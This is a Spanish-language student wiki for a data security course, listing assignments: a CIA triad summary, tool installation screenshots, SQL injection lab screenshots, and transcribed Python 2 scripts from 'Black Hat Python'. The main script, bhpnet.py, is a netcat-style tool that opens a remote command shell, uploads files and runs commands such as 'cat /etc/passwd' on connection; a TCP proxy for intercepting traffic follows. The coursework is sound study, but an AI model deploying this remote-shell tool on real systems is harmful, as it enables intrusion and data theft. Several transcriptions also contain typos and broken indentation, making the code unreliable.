# Wiki de Seguridad Informática

## Tareas y Actividades

### Tarea #998 - Crear Repositorio para Portafolio de Evidencias

![Portafolio de Evidencias](https://github.com/2Biliouscard9/Seguridad-de-Datos/assets/79061389/e0004add-b909-4ac1-bdf7-8e4a8a45f74a)

---

### Tarea #995 - Conceptos Básicos de Seguridad

#### Triada CIA

1. **Confidencialidad:** Garantiza que la información es accesible solo para aquellos autorizados a verla. Se protege mediante contraseñas, cifrado, y control de acceso.
2. **Integridad:** Asegura que la información sea precisa y completa, y que no ha sido modificada de manera no autorizada.
3. **Disponibilidad:** Se refiere a que la información esté disponible y accesible para los usuarios autorizados cuando la necesiten.

---

### Tarea #994 - Instalar Parrotsec

![Instalación de Parrotsec](https://github.com/2Biliouscard9/Seguridad-de-Datos/assets/79061389/d31e4cd7-9768-4221-9b45-6e8712c06edf)

---
### Tarea #990 
- #### Instalar Vagrant

![image](https://github.com/2Biliouscard9/Seguridad-de-Datos/assets/79061389/0a6c70a0-e5b4-4bdf-911d-fa00806de0fc)

- #### Instalar VirtualBox

![image](https://github.com/2Biliouscard9/Seguridad-de-Datos/assets/79061389/0549c727-459e-4fef-b5bc-8e967fcdd7ac)

- #### Instalar Python

![image](https://github.com/2Biliouscard9/Seguridad-de-Datos/assets/79061389/f51024e5-826b-43a1-a6e3-c4640ab9a0d5)

- #### Instalar Wireshark

![image](https://github.com/2Biliouscard9/Seguridad-de-Datos/assets/79061389/55f3dfb8-7454-4459-b8f2-c5bc7ece4af4)

- #### Instalar Docker Desktop

![image](https://github.com/2Biliouscard9/Seguridad-de-Datos/assets/79061389/7d0a0d46-6959-4a17-9520-ac45f72e2bfd)

---
### Tarea #988 - Transcribir Scripts de Black Hat Python para Pentesters

#### 1. netcap.py - Herramienta de Red BHP

Descripción: Herramienta de red básica escrita en Python. Permite escuchar en un puerto, ejecutar comandos, transferir archivos, etc.

```python
import sys
import socket
import getopt
import threading
import subprocess

# define some global variables
listen				= False
command				= False
upload				= False
execute				= ""
target				= ""
upload_destination	= ""
port				= 0

def usage():
	print "BHP Net Tool"
	print
	print "Usage: bhpnet.py -t target_host -p port"
	print "-l --listen				- listen on [host]:[port] for incoming connections"
	print "-e --execute=file_to_run - execute the given file upon receiving a connection"
	print "-c --command				- initialize a command shell"
	print "-u --upload=destination 	- upon receiving connection upload a file and write to [destination]"
	print
	print
	print "Examples: "
	print "bhpnet.py -t 192.168.0.1 -p 5555 -l -c"
	print "bhpnet.py -t 192.168.0.1 -p 5555 -l -u=c:\\target.exe"
	print "bhpnet.py -t 192.168.0.1 -p 5555 -l -e=\"cat /etc/passwd\""
	print "echo 'ABCDEFGHI' | ./bhpnet.py -t 192.168.11.12 -p 135"
	sys.exit(0)

def main():
	global listen
	global port
	global execute
	global command
	global upload_destination
	global target

	if not len(sys.argv[1:]):
		usage()

	# read the commandline options
	try:
		opts, args = getopt.getopt(sys.argv[1:],"hle:t:p:cu:",["help","listen","execute","target","port","command","upload"])
	except getopt.GetoptError as err:
		print str(err)
		usage()


	for o,a in opts:
		if o in ("-h","--help"):
			usage()
		elif o in ("-l","--listen"):
			listen = True
		elif o in ("-e", "--execute"):
			execute = a
		elif o in ("-c", "--commandshell"):
			command = True
		elif o in ("-u", "--upload"):
			upload_destination = a
		elif o in ("-t", "--target"):
			target = a
		elif o in ("-p", "--port"):
			port = int(a)
		else:
			assert False,"Unhandled option"

	# are we going to listen or just send data from stdin?
	if not listen and len(target) and port > 0:

		# read in the buffer from the commandline
		# this will block, so send CTRL-D if not sending input
		# to stdin
		buffer = sys.stdin.read()

		# send data off
		client_sender(buffer)

	# we are going to listen and potentially
	# upload things, execute commands, and drop a shell back
	# depending on our command line options above
	if listen:
		server_loop()

def client_sender(buffer):

	client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

	try:
		# connect to our target host
		client.connect((target,port))

		if len(buffer):
			client.send(buffer)
		while True:

			# now wait for data back
			recv_len = 1
			response = ""

			while recv_len:

				data		 = client,recv(4096)
				recv_len 	 = len(data)
				response	+=	data

				if recv_len < 4096:
					break

			print response,

			# wait for more input
			buffer = raw_input("")
			buffer += "\n"

			# send it off
			client.send(buffer)


	except:

		print "[*] Exception! Exiting."

		# tear down the connection
		client.close()

def server_loop():
	global target

	# if no target is defined, we listen on all interfaces
	if not len(target):
		target = "0.0.0.0"

	server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
	server.bind((target,port))

	server.listen(5)

	while True:
		client.socket, addr = server.accept()

		# spin off a thread to handle our new client
		client_thread = threading.Thread(target=client_handler, args=(client_socket,))
		client_thread.start()

def run_command(command):

	# trim the newline
	command = command.rstrip()

	# run the command and get the output back
	try:
		output = subprocess.check_output(command,stderr=subprocess.STDOUT, shell=True)
	except:
		output = "Failed to execute command.\r\n"

	# send the output back to the client
	return output

def client_handler(client_socket):
	global upload
	global execute
	global command

	# check for upload
	if len(upload_destination):

		# read in all of the bytes and write to our destination
		file_buffer = ""

		# keep reading data unitl none is available
		while True:
			data = client_socket.recv(1024)

			if not data:
				break
			else:
				file_buffer += data

		# now we take these bytes and try to write them out
		try:
			file_descriptor = open(upload_destination,"wb")
			file_descriptor.write(file_buffer)
			file_descriptor.close()

			# acknowledge that we wrote the file out
			client_socket.send("Successfully saved file to %s\r\n" % upload_destination)
		except:
			client_socket.send("Failed to save file to %s\r\n" % upload_destination)


	# check for command execution
	if len(execute):

		#run the command
		output = run_command(execute)

		client_socket.send(output)


	# now we go into another loop if a command shell was requested
	if command:

		while True:
			# show a simple prompt
			client_socket.send("<BHP:#> ")

				# now we receive until we see a linefeed (enter key)
			cmd_buffer = ""
			while "\n" not in cmd_buffer:
				cmd_buffer += client_socket.recv(1024)


			# send back the command output
			response = run_command(cmd_buffer)

			# send back the response
			client_socket.send(response)

main ()
```
#### 2. tcpclient.py - Ejemplo de Cliente de Socket en Python

El siguiente es un ejemplo de cómo crear un cliente de socket en Python para conectarse a un servidor web (en este caso, www.google.com) en el puerto 80 y realizar una solicitud HTTP simple. Este código es un ejemplo básico de interacción de red utilizando sockets en Python.

```python
import socket

target_host = "www.google.com"
target_port = 80

# create a socket object
client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

# connect the client
client.connect((target_host, target_port))

# send some data
client.send("GET / HTTP/1.1\r\nHost: google.com\r\n\r\n")

# receive some data
response = client.recv(4096)

print response
```
#### 3. tcpproxy.py - TCP Proxy Script en Python

Este script es un ejemplo de un proxy TCP implementado en Python. Puede ser utilizado para interceptar y modificar el tráfico de red entre un cliente y un servidor. Es útil para fines de depuración y análisis de red.

```python

import sys
import socket
import threading
def server_loop(local_host,local_port,remote_host,remote_port,receive_first):

	server = socket.socket(socket.AF_INET,socket.SOCK_STREAM)

	try:
		server.bind((local_host,local_port))
	except:
				print "[!!] Failed to listen on $s:$d" % (local_host,local_port)
				print "[!!] Check for other listening sockets or correct permissions."
				sys.exit(0)
				print "[*] Listening on $s:$d" % (local_host,local_port)
		
		
				server.listen(5)

				while True:
					client_socket, addr = server.accept()

					# print out the local connection information
					print "[==>] Received incoming connection from %s:%d" % (addr[0],addr[1])

					# start a thread to talk to the remote host
					proxy_thread = threading.Thread(target=proxy_handler,args=(client_socket,remote_host,remote_port,receive_first))

					proxy_thread.start()

def main():

	# no fancy command-line parsing here
	if len(sys.argv[1:]) != 5:
		print "Usage: ./tcpproxy.py [localhost] [localport] [remotehost] [remoteport] [receive_first]"
		print "Example: ./tcpproxy.py 127.0.0.1 9000 10.12.132.1 9000 True"
		sys.exit(0)

	# setup local listening parameters
	local_host = sys.argv[1]
	local_port = int(sys.argv[2])

	# setup remote target
	remote_host = sys.argv[3]
	remote_port = int(sys.argv[4])

	# this tells our proxy to connect and receive data
	# before sending to the remote host
	receive_first = sys.argv[5]

	if "True" in receive_first:
		receive_first = True
	else:
		receive_first = False


	# now spin up our listening socket
	server_loop(local_host,local_port,remote_host,remote_port,receive_first)

main()

def proxy_handler(client_socket, remote_host, remote_port, receive_first):

	# connect to the remote host
	remote_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

	# receive data from the remote end if necessary
	if receive_first:

		remote_buffer = receive_from(remote_socket)
		hexdump(remote_buffer)

		# send it to our response handler
		remote_buffer = response_handler(remote_socket)

		# if we have data to send to our local client, send it
		if len(remote_buffer):
			print "[<==] Sending %d bytes to localhost." % len(remote_buffer)
			client_socket.send(remote_buffer)
	# now lets loop and read from local,
		# send to remote, send to local
	# rinse, wash, repeat
	while True:

		# read from local host
		local_buffer = receive_from(client_socket)


		if len(local_buffer):

			print "[==>] Received %d bytes from localhost." % len(local_buffer)
			hexdump(local_buffer)

			# send it to our request handler
			local_buffer = request_handler(local_buffer)

			# send off the data to the remote host
			remote_socket.send(local_buffer)
			print "[==>] Sent to remote."

			# receive back to response
			remote_buffer = receive_from(remote_socket)

			if len(remote_buffer):

				print "[<==] Received %d bytes from remote." % len(remote_buffer)
				hexdump(remote_buffer)

				# send to our response handler
				remote_buffer = response_handler(remote_buffer)

				# send the response to the local socket
				client_socket.send(remote_buffer)

				print "[<==] Sent to localhost."

			# if no more data on either side, close the connections
			if not len(local_buffer) or not len(remote_buffer):
				client_socket.close()
				remote_socket.close()
				print "[*] No more data. Closing connections."

				break

# this is a pretty hex dumping function directly taken from
# the comments here:
# http://code.activestate.com/recipes/142812-hex-dumper/
def hexdump(src, length=16):
	result = []
	digits = 4 if isinstance(src, unicode) else 2

	for i in xrange(0, len(src), length):
		s = sr[i:i+length]
		hexa = b' '.join(["%0*X" % (digits, ord(x)) for x in s])
		text = b''join([x if 0x20 <= ord(x) < 0x7F else b'.' for x in s])
		result.append( b"%04X   %-*s   %s" % (i, length*(digits + 1), hexa, text) )

	print b'\n'.join(result)

def receive_from(connection):

	buffer = ""

	# We set a 2 second timeout; depending on your
	# target, this may need to be adjusted
	connection.settimeout(2)

		try:
			# keep reading into the buffer until
			# there's no more data
			# or we time out
			while True:
				data = connection.recv(4096)

				if not data:
					break

				buffer += data

		except:
		pass

		return buffer

# modify any requests destined for the remote host
def request_handler(buffer):
	# perform packet modifications
	return buffer

# modify any response destined for the local host
def response_handler(buffer):
	# perform packet modifications
	return buffer
```

#### 4. tcpserver.py - Ejemplo de Servidor de Sockets en Python

Este código muestra cómo configurar un servidor de sockets básico en Python. El servidor escucha en el puerto 9999 y acepta conexiones entrantes. Para cada cliente que se conecta, el servidor recibe un mensaje, imprime el mensaje y luego responde con un "ACK" antes de cerrar la conexión. Este es un ejemplo simple para demostrar la creación de un servidor de sockets y la gestión de clientes en Python.

```python
import socket
import threading

bind_ip = "0.0.0.0"
bind_port = 9999

server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

server.bind((bind_ip, bind_port))

server.listen(5)

print "[*] Listening on %s:%d" % (bind_ip, bind_port)

# this is our client-handling thread
def handle_client(client_socket):

    # print out what the client sends
    request = client_socket.recv(1024)

    print "[*] Received: %s" % request

    # send back a packet
    client_socket.send("ACK!")

    client_socket.close()

while True:

    client, addr = server.accept()

    print "[*] Accepted connection from: %s:%d" % (addr[0], addr[1])

    # spin up our client thread to handle incoming data
    client_handler = threading.Thread(target=handle_client, args=(client,))
    client_handler.start()
```

#### 5. udpclient.py - Ejemplo de Cliente de Socket UDP en Python

Este código muestra cómo crear un cliente de socket UDP básico en Python. Está configurado para enviar datos a un servidor local en el puerto 80 y esperar una respuesta. Este es un ejemplo simple de cómo se pueden usar sockets UDP para la comunicación de red en Python.

```python
import socket

target_host = "127.0.0.1"
target_port = 80

# create a socket object
client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

# send some data
client.sendto("AAABBBCCC", (target_host, target_port))

# receive some data
data, addr = client.recvfrom(4096)

print data
```
---
### Tarea #985 - Realizar los ejercicios de SQLInjection de https://portswigger.net/web-security/sql-injection
![SQL Injection 1](https://github.com/2Biliouscard9/Seguridad-de-Datos/assets/79061389/d1a1b937-f595-448f-aeb2-4fd05e4d7a0c)
![SQL Injection 2](https://github.com/2Biliouscard9/Seguridad-de-Datos/assets/79061389/97b07542-9fc4-48ee-86ab-9b6f67dc82a3)
![SQL Injection 3](https://github.com/2Biliouscard9/Seguridad-de-Datos/assets/79061389/9f3f450b-e7f6-46fd-8b9d-503103ded85f)
![SQL Injection 4](https://github.com/2Biliouscard9/Seguridad-de-Datos/assets/79061389/c97ca0ea-8613-4b68-8891-b033d47a6527)

